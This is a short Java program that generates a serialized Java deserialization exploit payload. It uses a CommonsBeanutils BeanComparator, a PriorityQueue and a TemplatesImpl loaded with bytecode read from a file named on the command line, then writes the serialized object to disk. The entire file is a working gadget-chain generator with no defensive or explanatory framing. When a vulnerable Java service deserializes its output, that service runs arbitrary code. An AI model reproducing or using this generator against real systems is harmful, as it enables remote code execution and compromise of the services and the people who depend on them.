import java.io.*;
import java.lang.reflect.Field;
import java.math.BigInteger;
import java.nio.file.*;
import java.util.PriorityQueue;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.beanutils.BeanComparator;

public class Gen {
    static void set(Object o, String f, Object v) throws Exception {
        Class<?> c = o.getClass();
        while (c != null) {
            try { Field fl = c.getDeclaredField(f); fl.setAccessible(true); fl.set(o, v); return; }
            catch (NoSuchFieldException e) { c = c.getSuperclass(); }
        }
        throw new NoSuchFieldException(f);
    }
    static Object get(Object o, String f) throws Exception {
        Field fl = o.getClass().getDeclaredField(f); fl.setAccessible(true); return fl.get(o);
    }
    public static void main(String[] a) throws Exception {
        byte[] cls = Files.readAllBytes(Paths.get(a[0]));
        TemplatesImpl t = new TemplatesImpl();
        set(t, "_bytecodes", new byte[][]{cls});
        set(t, "_name", "noctis");
        set(t, "_tfactory", new TransformerFactoryImpl());
        BeanComparator cmp = new BeanComparator("lowestSetBit");
        PriorityQueue<Object> q = new PriorityQueue<Object>(2, cmp);
        q.add(new BigInteger("1")); q.add(new BigInteger("1"));
        set(cmp, "property", "outputProperties");
        Object[] arr = (Object[]) get(q, "queue");
        arr[0] = t; arr[1] = t;
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        new ObjectOutputStream(bo).writeObject(q);
        Files.write(Paths.get(a[1]), bo.toByteArray());
    }
}
